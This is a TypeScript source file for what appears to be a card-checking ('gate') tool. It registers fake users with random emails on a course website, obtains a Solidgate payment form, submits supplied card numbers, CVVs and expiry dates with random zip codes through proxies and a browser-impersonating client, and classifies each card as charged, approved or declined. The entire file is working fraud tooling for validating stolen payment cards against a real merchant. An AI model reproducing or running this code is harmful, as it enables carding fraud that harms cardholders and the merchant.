import { randomUUID } from "node:crypto";
import { Impit } from "impit";
import type { GateModule, GateResult } from "@/models/gate";
import { classifyStatus, responses } from "@/gates/solidgate/responses";

const coursivApi = "https://api.production.coursiv.io";
const solidRpc = "https://form-v2.solidgate.com";
const funnelToken =
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI5OTkiLCJuYW1lIjoiUHJvc3BlcmkgRnVubmVsIiwiaWF0IjoxNTE2MjM5MDIyfQ.bSEiv7jLIV1yNh5YsV6WXtza5j2g78YlEbVUjEwJmcw";
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
const timeoutMs = 60_000;

const offerId = "cd0d0af5-a4e7-42c3-a1c7-597aeac4a6cc";
const pricingId = "cd0d0af5-a4e7-42c3-a1c7-597aeac4a6cc";
const release = "payment-form-v1.831.1";
const version = "1.831.1";

const emailDomains = ["gmail.com", "outlook.com", "yahoo.com"];
const zipCodes = ["10090", "10081", "10001", "10011", "10018"];

function digits(length: number): string {
  let out = "";
  for (let index = 0; index < length; index += 1) {
    out += String(Math.floor(Math.random() * 10));
  }
  return out;
}

function randomEmail(): string {
  const domain = emailDomains[Math.floor(Math.random() * emailDomains.length)] as string;
  return `user${digits(10)}@${domain}`;
}

function pick(list: readonly string[]): string {
  return list[Math.floor(Math.random() * list.length)] as string;
}

function expMonth(month: number): string {
  return String(month).padStart(2, "0");
}

function expYear(year: number): string {
  const value = String(year);
  return value.length === 2 ? `20${value}` : value;
}

type Http = (
  url: string,
  init?: RequestInit,
) => Promise<{ status: number; text: () => Promise<string> }>;

function createHttp(proxyUrl: string | undefined): Http {
  const client = new Impit({
    browser: "chrome",
    proxyUrl,
    timeout: timeoutMs,
    ignoreTlsErrors: true,
  });
  return async (url, init = {}) => {
    const headers: Record<string, string> = {};
    if (init.headers) {
      for (const [key, value] of new Headers(init.headers).entries()) {
        headers[key] = value;
      }
    }
    const response = await client.fetch(url, {
      method: (init.method ?? "GET") as "GET" | "POST",
      headers,
      body: init.body as string | undefined,
    });
    return { status: response.status, text: () => response.text() };
  };
}

type Json = Record<string, unknown>;

function parseJson(text: string): Json {
  try {
    const parsed = JSON.parse(text) as unknown;
    if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) {
      return parsed as Json;
    }
  } catch {
    void 0;
  }
  return {};
}

function asRecord(value: unknown): Json {
  return value && typeof value === "object" && !Array.isArray(value)
    ? (value as Json)
    : {};
}

type CardForm = {
  readonly merchant: string;
  readonly signature: string;
  readonly paymentIntent: string;
};

async function createCardForm(
  http: Http,
  email: string,
): Promise<{ readonly orderId: string; readonly form: CardForm } | { readonly error: string }> {
  const userResponse = await http(`${coursivApi}/users/create/`, {
    method: "POST",
    headers: {
      accept: "application/json, text/plain, */*",
      "content-type": "application/json",
      authorization: `Bearer ${funnelToken}`,
      origin: "https://coursiv.io",
      referer: "https://coursiv.io/",
      "user-agent": userAgent,
      "x-zmrn-attribution-id": randomUUID(),
    },
    body: JSON.stringify({
      email,
      language: "en",
      attribution: { attributed_at: null, session_id: null },
      analytics_device_id: randomUUID(),
    }),
  });
  if (userResponse.status >= 400) {
    return { error: `User create failed (${userResponse.status})` };
  }
  const user = parseJson(await userResponse.text());
  const userId = typeof user.id === "number" ? user.id : Number(user.id);
  if (!Number.isFinite(userId) || userId <= 0) {
    return { error: "User id missing" };
  }

  const formsResponse = await http(`${coursivApi}/payments/solid/forms/`, {
    method: "POST",
    headers: {
      accept: "application/json",
      "content-type": "application/json",
      authorization: `Bearer ${funnelToken}`,
      origin: "https://coursiv.io",
      referer: "https://coursiv.io/",
      "user-agent": userAgent,
    },
    body: JSON.stringify({
      offer_id: offerId,
      pricing_id: pricingId,
      user_id: userId,
      email,
      country_code: "USA",
      lazy: true,
      language: "en",
    }),
  });
  if (formsResponse.status >= 400) {
    return { error: `Form create failed (${formsResponse.status})` };
  }
  const order = parseJson(await formsResponse.text());
  const orderId = typeof order.order_id === "string" ? order.order_id : "";
  if (!orderId) {
    return { error: "Order id missing" };
  }

  for (let attempt = 0; attempt < 6; attempt += 1) {
    const statusResponse = await http(
      `${coursivApi}/payments/solid/forms/${orderId}/status/?user_id=${userId}`,
      {
        headers: {
          accept: "application/json",
          authorization: `Bearer ${funnelToken}`,
          origin: "https://coursiv.io",
          referer: "https://coursiv.io/",
          "user-agent": userAgent,
        },
      },
    );
    if (statusResponse.status < 400) {
      const statusJson = parseJson(await statusResponse.text());
      const forms = Array.isArray(statusJson.forms) ? statusJson.forms : [];
      for (const entry of forms) {
        const form = asRecord(entry);
        if (form.type !== "CARD") continue;
        const inner = asRecord(form.form);
        const merchant = typeof inner.merchant === "string" ? inner.merchant : "";
        const signature = typeof inner.signature === "string" ? inner.signature : "";
        const paymentIntent = typeof inner.payment_intent === "string" ? inner.payment_intent : "";
        if (merchant && signature && paymentIntent) {
          return { orderId, form: { merchant, signature, paymentIntent } };
        }
      }
    }
    await new Promise((resolve) => setTimeout(resolve, 800));
  }
  return { error: "Card form not ready" };
}

type IntentSession = { readonly intentId: string; readonly token: string };

async function initIntent(http: Http, form: CardForm): Promise<IntentSession | { readonly error: string }> {
  const response = await http(
    `${solidRpc}/rpc/ui2/provider.payment_form.intent.v1alpha1.IntentService/Init`,
    {
      method: "POST",
      headers: {
        accept: "*/*",
        "content-type": "application/json",
        Merchant: form.merchant,
        "Merchant-Signature": form.signature,
        origin: solidRpc,
        referer: `${solidRpc}/version/${release}`,
        "user-agent": userAgent,
      },
      body: JSON.stringify({ paymentIntent: form.paymentIntent, version }),
    },
  );
  if (response.status >= 400) {
    return { error: `Intent init failed (${response.status})` };
  }
  const payload = parseJson(await response.text());
  const data = asRecord(payload.data);
  const intentId = typeof data.id === "string" ? data.id : "";
  const token = typeof data.token === "string" ? data.token : "";
  if (!intentId || !token) {
    return { error: "Intent token missing" };
  }
  return { intentId, token };
}

function sessionId(intentId: string): string {
  const hex = randomUUID().replace(/-/g, "");
  const part = (length: number, upper: boolean) => {
    const chunk = hex.slice(0, length);
    return upper ? chunk.toUpperCase() : chunk;
  };
  const suffix = hex.slice(0, 12);
  return `pf_${part(8, false)}-${part(5, false)}-${part(5, false)}-${part(5, false)}-${suffix}-${intentId}`;
}

export const gate: GateModule = {
  command: "sgd",
  category: "charge",
  async check({ card, parsedProxy }) {
    const http = createHttp(parsedProxy?.url);
    try {
      const email = randomEmail();
      const created = await createCardForm(http, email);
      if ("error" in created) {
        return responses.error(created.error);
      }

      const session = await initIntent(http, created.form);
      if ("error" in session) {
        return responses.error(session.error);
      }

      const payResponse = await http(`${solidRpc}/api/v2/ui2/card/pay/${session.intentId}`, {
        method: "POST",
        headers: {
          accept: "*/*",
          "content-type": "application/json",
          authorization: `Bearer ${session.token}`,
          guid: session.intentId,
          origin: solidRpc,
          referer: `${solidRpc}/version/${release}`,
          "user-agent": userAgent,
          "x-release": release,
        },
        body: JSON.stringify({
          card_exp_month: expMonth(card.month),
          card_exp_year: expYear(card.year),
          card_number: card.number,
          card_cvv: card.cvv,
          zip_code: pick(zipCodes),
          payment_session_id: sessionId(session.intentId),
        }),
      });
      if (payResponse.status >= 400) {
        const payText = await payResponse.text();
        const payJson = parseJson(payText);
        const error = asRecord(payJson.error);
        const message =
          typeof error.recommendedMessageForUser === "string"
            ? error.recommendedMessageForUser
            : Array.isArray(error.messages) && typeof error.messages[0] === "string"
              ? error.messages[0]
              : `Payment failed (${payResponse.status})`;
        return responses.error(message);
      }
      const payBody = parseJson(await payResponse.text());

      for (let attempt = 0; attempt < 8; attempt += 1) {
        const statusResponse = await http(
          `${solidRpc}/rpc/ui2/provider.payment_form.status.v1alpha1.StatusService/Status`,
          {
            method: "POST",
            headers: {
              accept: "*/*",
              "content-type": "application/json",
              authorization: `Bearer ${session.token}`,
              guid: session.intentId,
              origin: solidRpc,
              referer: `${solidRpc}/version/${release}`,
              "user-agent": userAgent,
            },
            body: JSON.stringify({ intentId: session.intentId }),
          },
        );
        if (statusResponse.status < 400) {
          const statusJson = parseJson(await statusResponse.text());
          const result: GateResult = classifyStatus(statusJson);
          const orderRecord = asRecord(statusJson.order);
          const orderStatus = typeof orderRecord.status === "string" ? orderRecord.status : "";
          const settled =
            orderStatus === "ORDER_STATUS_SUCCESS" ||
            orderStatus === "ORDER_STATUS_AUTHORIZED" ||
            orderStatus === "ORDER_STATUS_AUTH_FAILED" ||
            orderStatus === "ORDER_STATUS_FAIL";
          if (settled) {
            return result;
          }
          if (result.status === "declined") {
            return result;
          }
          if (result.status === "approved" && result.response !== "Processing") {
            return result;
          }
        }
        await new Promise((resolve) => setTimeout(resolve, 1000));
      }

      const payOrder = asRecord(payBody.order);
      const payStatus = typeof payOrder.status === "string" ? payOrder.status : "";
      if (payStatus === "approved" || payStatus === "success") {
        return responses.charged();
      }
      return responses.declined("Processing");
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};